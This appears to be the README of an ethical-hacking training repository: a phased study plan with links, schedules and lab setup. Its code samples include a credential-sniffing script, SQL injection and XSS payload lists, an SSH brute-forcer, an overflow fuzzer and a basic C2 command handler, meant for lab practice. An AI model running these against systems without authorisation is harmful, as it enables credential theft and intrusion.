# 🛡️ CyberSec Odyssey: The Complete Practical Syllabus

*A living, breathing roadmap from absolute beginner to professional security tester. This is not a list of topics—it's a syllabus of action.*

---

## 🎓 NEW: The Complete Interactive Curriculum

This repo now includes a **deeply-explained, interactive curriculum that maps the *entire* security field** — every major domain, every core concept, explained in plain English with self-check questions, hands-on labs, and a browser-based quiz.

> 🗺️ **Start here → [`curriculum/README.md`](curriculum/README.md)** — the complete map of the security field (12 pillars, nothing left out).
>
> 🧠 **Interactive trainer → [`curriculum/quiz.html`](curriculum/quiz.html)** — a self-scoring quiz + progress tracker that runs in your browser (just open the file, no server needed).
>
> 🧪 **Labs & challenges → [`curriculum/INTERACTIVE.md`](curriculum/INTERACTIVE.md)** — hands-on labs, a 40-question quiz bank, and capstone challenges.
>
> 📘 **Glossary → [`curriculum/GLOSSARY.md`](curriculum/GLOSSARY.md)** — every acronym and term, defined.

**The 12 chapters** (each is a deep dive with 📖 concepts, 🧠 check-yourself questions, 🧪 try-it labs, 🎯 challenges, and ⚠️ ethics/law):

| | Chapter | | Chapter |
|---|---|---|---|
| 01 | [Foundations & Core Concepts](curriculum/01-foundations.md) | 07 | [Cloud & Container Security](curriculum/07-cloud-security.md) |
| 02 | [Governance, Risk & Compliance](curriculum/02-grc.md) | 08 | [Cryptography](curriculum/08-cryptography.md) |
| 03 | [Identity & Access Management](curriculum/03-iam.md) | 09 | [Offensive Security (Red Team)](curriculum/09-offensive-security.md) |
| 04 | [Network Security](curriculum/04-network-security.md) | 10 | [Defensive Security (Blue Team)](curriculum/10-defensive-security.md) |
| 05 | [Endpoint & OS Security](curriculum/05-endpoint-os.md) | 11 | [Specialized & Emerging Domains](curriculum/11-specialized-domains.md) |
| 06 | [Application Security](curriculum/06-appsec.md) | 12 | [Human Factors, Ethics & Careers](curriculum/12-human-and-career.md) |

The original action-oriented syllabus below still stands — the curriculum **explains the concepts**, and the phase folders + syllabus **give you the hands-on reps.**

---

## 📚 Table of Contents
- [Phase 1: The Foundation (Months 0-6)](#phase-1-the-foundation-months-0-6)
- [Phase 2: The Attacker's Toolkit (Months 6-18)](#phase-2-the-attackers-toolkit-months-6-18)
- [Phase 3: Professional Tradecraft (Months 18+)](#phase-3-professional-tradecraft-months-18)
- [Training Platform Comparison](#training-platform-comparison)
- [Weekly Study Template](#weekly-study-template)
- [Contribution Guidelines](#contribution-guidelines)

---

## Phase 1: The Foundation (Months 0-6)
**Goal**: Build your home lab and develop core technical skills through daily hands-on practice.

### Week 1-4: Lab Setup & Linux Immersion
**Daily Practice**:
- 1 hour Linux command line practice
- 30 minutes Python basics

**Hands-On Projects**:
1. **Build Your Home Lab**:
   ```bash
   # Install VirtualBox and create three VMs:
   # 1. Kali Linux (Attack Machine)
   # 2. Metasploitable 2 (Vulnerable Target)
   # 3. Windows 10 (for diversity)
   
   # Configure host-only networking
   VBoxManage hostonlyif create
   VBoxManage modifyvm "Kali" --nic1 hostonly --hostonlyadapter1 vboxnet0
   ```

2. **Linux Survival Challenge**:
   - Complete [Linux Journey](https://linuxjourney.com/)
   - Write 10 Bash scripts for automation:
     ```bash
     # Script 1: Auto-update and clean
     #!/bin/bash
     sudo apt update && sudo apt upgrade -y
     sudo apt autoremove -y
     echo "System updated on $(date)" >> /var/log/auto_update.log
     ```

**Key Tutorials**:
- [The Cyber Mentor - Practical Ethical Hacking](https://academy.tcm-sec.com/p/practical-ethical-hacking-the-complete-course) (Sections 1-4)
- [TryHackMe - Complete Beginner Path](https://tryhackme.com/path/outline/beginner) (All rooms)
- [OverTheWire Bandit](https://overthewire.org/wargames/bandit/) (Levels 0-20)

### Week 5-12: Networking & Python for Hacking
**Daily Practice**:
- 30 minutes packet analysis in Wireshark
- 1 hour Python scripting

**Hands-On Projects**:
1. **Network Scanner**:
   ```python
   # Advanced scanner with threading
   import socket
   import threading
   from queue import Queue
   
   def port_scan(port):
       try:
           sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
           sock.settimeout(1)
           result = sock.connect_ex((target, port))
           if result == 0:
               print(f"Port {port}: OPEN")
               service = socket.getservbyport(port, 'tcp')
               print(f"  Service: {service}")
           sock.close()
       except:
           pass
   
   # Threaded implementation
   def threader():
       while True:
           worker = q.get()
           port_scan(worker)
           q.task_done()
   
   target = "192.168.1.1"
   q = Queue()
   
   for x in range(100):
       t = threading.Thread(target=threader)
       t.daemon = True
       t.start()
   
   for worker in range(1, 1025):
       q.put(worker)
   
   q.join()
   ```

2. **Packet Sniffer**:
   ```python
   # Basic sniffer using scapy
   from scapy.all import *
   
   def packet_callback(packet):
       if packet[TCP].payload:
           mail_packet = str(packet[TCP].payload)
           if "user" in mail_packet.lower() or "pass" in mail_packet.lower():
               print(f"[*] Server: {packet[IP].dst}")
               print(f"[*] {packet[TCP].payload}")
   
   sniff(filter="tcp port 110 or tcp port 25 or tcp port 143", 
         prn=packet_callback, store=0)
   ```

**Key Tutorials**:
- [Python for Penetration Testing](https://www.youtube.com/playlist?list=PL6gx4Cwl9DGDj2k2Qd9ZcVZEeuq1-ERZt)
- [Wireshark for Beginners](https://www.youtube.com/watch?v=lb1Dw0elw0Q)
- [Coursera - Python for Everybody](https://www.coursera.org/specializations/python) (First 3 courses)

### Week 13-24: Web Fundamentals & Reconnaissance
**Daily Practice**:
- 1 hour on TryHackMe web rooms
- 30 minutes Burp Suite practice

**Hands-On Projects**:
1. **Automated Recon Script**:
   ```python
   # Multi-tool reconnaissance script
   import os
   import subprocess
   
   def recon(domain):
       print(f"[*] Starting reconnaissance on {domain}")
       
       # WHOIS lookup
       print("[*] Performing WHOIS lookup...")
       os.system(f"whois {domain} > whois.txt")
       
       # Subdomain enumeration
       print("[*] Enumerating subdomains...")
       subprocess.run(["subfinder", "-d", domain, "-o", "subdomains.txt"])
       
       # Screenshotting
       print("[*] Taking screenshots...")
       subprocess.run(["aquatone", "-out", "aquatone", "-d", domain])
       
       print("[*] Reconnaissance complete!")
   
   if __name__ == "__main__":
       recon("example.com")
   ```

2. **Vulnerability Assessment**:
   - Scan Metasploitable with Nessus
   - Manually verify 5 critical findings
   - Write remediation recommendations

**Key Tutorials**:
- [PortSwigger Web Security Academy](https://portswigger.net/web-security) (All free modules)
- [OWASP Web Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [Burp Suite Certified Practitioner Preparation](https://portswigger.net/web-security/certification)

---

## Phase 2: The Attacker's Toolkit (Months 6-18)
**Goal**: Master penetration testing methodology and specialize in key attack vectors.

### Month 7-9: Web Application Security Deep Dive
**Weekly Structure**:
- Monday: OWASP Top 10 theory
- Tuesday: Practical labs
- Wednesday: Tool mastery
- Thursday: Capture The Flag
- Friday: Write-up and review

**Hands-On Projects**:
1. **SQL Injection Automation**:
   ```python
   # Custom SQLi testing tool
   import requests
   import sys
   
   def test_sqli(url, param):
       payloads = ["'", "' OR '1'='1", "' OR '1'='1' --", 
                  "' UNION SELECT null--", "' AND 1=2 UNION SELECT null,null--"]
       
       for payload in payloads:
           test_url = f"{url}?{param}={payload}"
           response = requests.get(test_url)
           
           if "error" in response.text.lower() or "syntax" in response.text.lower():
               print(f"[!] Possible SQLi with: {payload}")
               return True
       
       return False
   
   # Test all parameters
   url = "http://vulnerable-site.com/search"
   params = ["id", "user", "category"]
   
   for param in params:
       if test_sqli(url, param):
           print(f"[+] Vulnerable parameter: {param}")
   ```

2. **XSS Payload Generator**:
   ```python
   # Generate XSS payloads
   def generate_xss_payloads():
       payloads = [
           "<script>alert('XSS')</script>",
           "<img src=x onerror=alert(1)>",
           "<svg onload=alert(1)>",
           "javascript:alert(document.domain)",
           "\"><script>alert(1)</script>"
       ]
       
       # Encode variations
       encoded_payloads = []
       for payload in payloads:
           encoded = payload.replace("<", "%3C").replace(">", "%3E")
           encoded_payloads.append(encoded)
       
       return payloads + encoded_payloads
   ```

**Key Tutorials**:
- [Bug Bounty Hunter Methodology](https://www.youtube.com/watch?v=Qw1nNPiH_Go)
- [Web Hacking Pro Tips](https://www.youtube.com/c/InsiderPhD)
- [PentesterLab Web Exercises](https://pentesterlab.com/exercises)

### Month 10-12: Network Penetration Testing
**Hands-On Projects**:
1. **Active Directory Attack Lab**:
   ```powershell
   # PowerShell for AD enumeration
   # Enumerate users
   Get-ADUser -Filter * | Select-Object Name, SamAccountName
   
   # Check for constrained delegation
   Get-ADComputer -Filter {msDS-AllowedToDelegateTo -ne "$null"} -Properties msDS-AllowedToDelegateTo
   
   # Find users with SPNs (Kerberoasting)
   Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName
   ```

2. **Lateral Movement Automation**:
   ```python
   # Automated lateral movement framework
   import paramiko
   from getpass import getpass
   
   class LateralMovement:
       def __init__(self):
           self.sessions = []
       
       def ssh_bruteforce(self, target, user_list, pass_list):
           for user in user_list:
               for password in pass_list:
                   try:
                       ssh = paramiko.SSHClient()
                       ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                       ssh.connect(target, username=user, password=password, timeout=5)
                       print(f"[+] Success: {user}:{password}")
                       self.sessions.append(ssh)
                       return ssh
                   except:
                       continue
           return None
   ```

**Key Tutorials**:
- [HackTheBox Academy - Active Directory](https://academy.hackthebox.com/module/details/110)
- [Pentester Academy - Red Team Labs](https://www.pentesteracademy.com/redteamlab)
- [Offensive Security PEN-200 (OSCP Preparation)](https://www.offensive-security.com/pwk-oscp/)

### Month 13-18: Specialization & Certification Prep
**Choose Your Path**:
- **Web App Security**: Burp Suite Certified Practitioner
- **Network Security**: OSCP Certification
- **Cloud Security**: AWS/Azure Security Specialty

**Hands-On Projects**:
1. **Full-Scope Penetration Test**:
   ```
   Week 1-2: Scoping & Planning
   Week 3-4: External Testing
   Week 5-6: Internal Testing
   Week 7: Post-Exploitation
   Week 8: Reporting & Remediation
   ```

2. **Custom Tool Development**:
   ```python
   # Build your own security tool
   class CustomSecurityTool:
       def __init__(self):
           self.modules = {
               'recon': self.recon_module,
               'scan': self.scan_module,
               'exploit': self.exploit_module
           }
       
       def recon_module(self, target):
           # Implement your recon logic
           pass
       
       def scan_module(self, target):
           # Implement scanning logic
           pass
   ```

**Key Tutorials**:
- [Zero-Point Security - CRTP Preparation](https://training.zeropointsecurity.co.uk/courses/red-team-ops)
- [SANS SEC560](https://www.sans.org/cyber-security-courses/network-penetration-testing-ethical-hacking/)
- [INE Penetration Testing Student](https://my.ine.com/path/penetration-testing-student)

---

## Phase 3: Professional Tradecraft (Months 18+)
**Goal**: Master advanced techniques and contribute to the security community.

### Advanced Exploitation Development
**Hands-On Projects**:
1. **Buffer Overflow Exploit**:
   ```python
   # Structured exploit development
   import socket
   import struct
   
   class BufferOverflowExploit:
       def __init__(self, target_ip, target_port):
           self.target_ip = target_ip
           self.target_port = target_port
       
       def fuzz(self):
           # Fuzzing to find crash point
           for i in range(100, 10000, 100):
               buffer = b"A" * i
               self.send(buffer)
       
       def send(self, payload):
           try:
               sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
               sock.connect((self.target_ip, self.target_port))
               sock.send(payload)
               sock.close()
           except:
               print("[*] Crash detected")
   ```

2. **Custom C2 Framework**:
   ```python
   # Basic Command & Control
   import socket
   import threading
   import subprocess
   
   class C2Server:
       def __init__(self, host='0.0.0.0', port=4444):
           self.host = host
           self.port = port
           self.sessions = []
       
       def handler(self, client_socket):
           while True:
               cmd = client_socket.recv(1024)
               if cmd.decode().strip() == "exit":
                   break
               output = subprocess.run(cmd.decode().split(), 
                                      capture_output=True, shell=True)
               client_socket.send(output.stdout)
   ```

**Key Tutorials**:
- [Corelan Exploit Development](https://www.corelan-training.com/)
- [Sektor7 Malware Development](https://institute.sektor7.net/)
- [Offensive Security EXP-301 (OSEE)](https://www.offensive-security.com/awe-osee/)

### Red Teaming & Adversary Simulation
**Hands-On Projects**:
1. **Adversary Emulation with MITRE ATT&CK**:
   ```yaml
   # TTP mapping for your engagements
   phase: Initial Access
   technique: T1190 - Exploit Public-Facing Application
   procedure:
     - Use nuclei to scan for vulnerabilities
     - Exploit with custom payload
     - Establish foothold
   
   phase: Execution
   technique: T1059 - Command and Scripting Interpreter
   procedure:
     - PowerShell Empire
     - Python reverse shell
   ```

2. **Threat Intelligence Platform**:
   ```python
   # Automated threat intel gathering
   import requests
   from bs4 import BeautifulSoup
   
   class ThreatIntel:
       def get_cves(self, keyword):
           url = f"https://cve.mitre.org/cgi-bin/cvekey.cgi?keyword={keyword}"
           response = requests.get(url)
           soup = BeautifulSoup(response.text, 'html.parser')
           
           cves = []
           for row in soup.find_all('td'):
               if 'CVE-' in row.text:
                   cves.append(row.text)
           
           return cves
   ```

**Key Tutorials**:
- [MITRE ATT&CK Navigator](https://mitre-attack.github.io/attack-navigator/)
- [Red Team Village Resources](https://redteamvillage.io/resources/)
- [Adversary Tactics: Red Team Operations](https://www.amazon.com/dp/1119787461)

---

## Training Platform Comparison

| Platform | Best For | Cost | Time Commitment | Prerequisites |
|----------|----------|------|----------------|---------------|
| **TryHackMe** | Absolute beginners | Free/$10-20/mo | 3-6 months | None |
| **HackTheBox** | Intermediate practice | Free/$20/mo | Ongoing | Basic Linux |
| **PortSwigger** | Web application security | Free | 2-3 months | HTTP basics |
| **PentesterLab** | Web exercises | $20-30/mo | 1-2 months | Basic web |
| **Offensive Security** | Certifications | $1000-2000+ | 3-6 months | Solid foundation |
| **INE** | Comprehensive learning | $750/year | Self-paced | Varies |

---

## Weekly Study Template

### Monday - Theory Day
```
8:00-9:00  - Review previous week
9:00-10:30 - Video tutorials
10:30-12:00 - Reading documentation
14:00-16:00 - Note taking & Anki cards
16:00-17:00 - Plan practical exercises
```

### Tuesday - Practical Day
```
8:00-10:00 - Hands-on labs
10:00-12:00 - Tool practice
14:00-16:00 - Script writing
16:00-17:00 - Troubleshooting
```

### Wednesday - Application Day
```
8:00-12:00 - CTF challenges
14:00-16:00 - Real-world scenarios
16:00-17:00 - Documentation
```

### Thursday - Deep Dive Day
```
8:00-10:00 - Research topic
10:00-12:00 - Write blog/tutorial
14:00-16:00 - Code review
16:00-17:00 - Community engagement
```

### Friday - Review Day
```
8:00-10:00 - Review mistakes
10:00-12:00 - Update notes
14:00-16:00 - Plan next week
16:00-17:00 - Share learnings
```

### Weekend - Project Day
```
4-8 hours on:
- Home lab expansion
- Tool development
- Write-up creation
- Certification study
```

---

## Contribution Guidelines

### Adding New Resources
1. Fork the repository
2. Add your resource in the appropriate section
3. Follow the existing format
4. Submit a pull request

### Resource Format
```markdown
### [Resource Name](URL)
**Type**: Video/Course/Book/Lab  
**Level**: Beginner/Intermediate/Advanced  
**Time Required**: X hours/days  
**Prerequisites**: List here  
**Key Topics Covered**: 
- Topic 1
- Topic 2
- Topic 3
```

### Quality Standards
- Must be hands-on/practical
- Preferably free or reasonably priced
- Up-to-date (within 2 years)
- Positive community feedback

---

## 📈 Progress Tracking

### Monthly Checklist
- [ ] Completed X labs
- [ ] Written Y write-ups
- [ ] Learned Z new tools
- [ ] Contributed to community

### Certification Timeline
```
Month 1-6:  CompTIA Security+ (Optional)
Month 7-12: eJPT or PNPT
Month 13-18: OSCP
Month 19-24: OSWP/OSWE or CISSP
Month 25+:  OSEE or specialized certs
```

### Skill Assessment
Rate yourself monthly (1-5) on:
- Network Security
- Web Application Security
- Operating Systems
- Programming/Scripting
- Documentation/Reporting

---

**Remember**: This is a marathon, not a sprint. Consistency beats intensity. 2 hours daily for 2 years is better than 8 hours for 2 months then burning out.

*"The expert in anything was once a beginner." — Helen Hayes*

---

## 🚀 Quick Start

### Lab Setup
```bash
# Set up your lab environment
bash lab-automation/vm-management/create-vms.sh

# Install dependencies
bash lab-automation/environment-setup/install-dependencies.sh
```

### CLI Tool
```bash
cd cli-tool
pip install -r requirements.txt
pip install -e .

# Use the CLI
cybersec-odyssey lab setup
cybersec-odyssey progress show
```

### Web Platform
```bash
# Start the web platform
docker-compose up

# Or start individually
cd web-platform/backend && uvicorn app.main:app
cd web-platform/frontend && npm start
```

### Tools UI
Access the web-based tools interface at `http://localhost:3000/tools` to execute security tools against web applications and routers through a user-friendly interface.

## 📁 Project Structure

- `phase1-foundation/` - Foundation scripts and labs (Months 0-6)
- `phase2-attackers-toolkit/` - Penetration testing tools (Months 6-18)
- `phase3-professional/` - Advanced exploitation and red teaming (Months 18+)
- `cli-tool/` - Command-line interface for lab and progress management
- `web-platform/` - Web application for learning management
- `lab-automation/` - Automated lab setup scripts
- `docs/` - Documentation and guides

## 📖 Documentation

- [Setup Guide](docs/setup-guide.md)
- [CLI Usage](docs/cli-usage.md)
- [API Documentation](docs/api-documentation.md)
- [Tools UI Guide](docs/tools-ui-guide.md)
- [Contribution Guide](docs/contribution-guide.md)
- [Tutorials and Resources](docs/tutorials-and-resources.md)
- [Weekly Study Template](docs/weekly-study-template.md)
- [Progress Tracking Templates](docs/progress-tracking-templates.md)

---
**Maintainer**: [Your Name Here]  
**Last Updated**: October 2023  
**License**: MIT - Use freely, contribute back  
**Star this repo if you found it helpful! ⭐**

*This syllabus is a living document. Contribute, suggest edits, and help others on their journey.*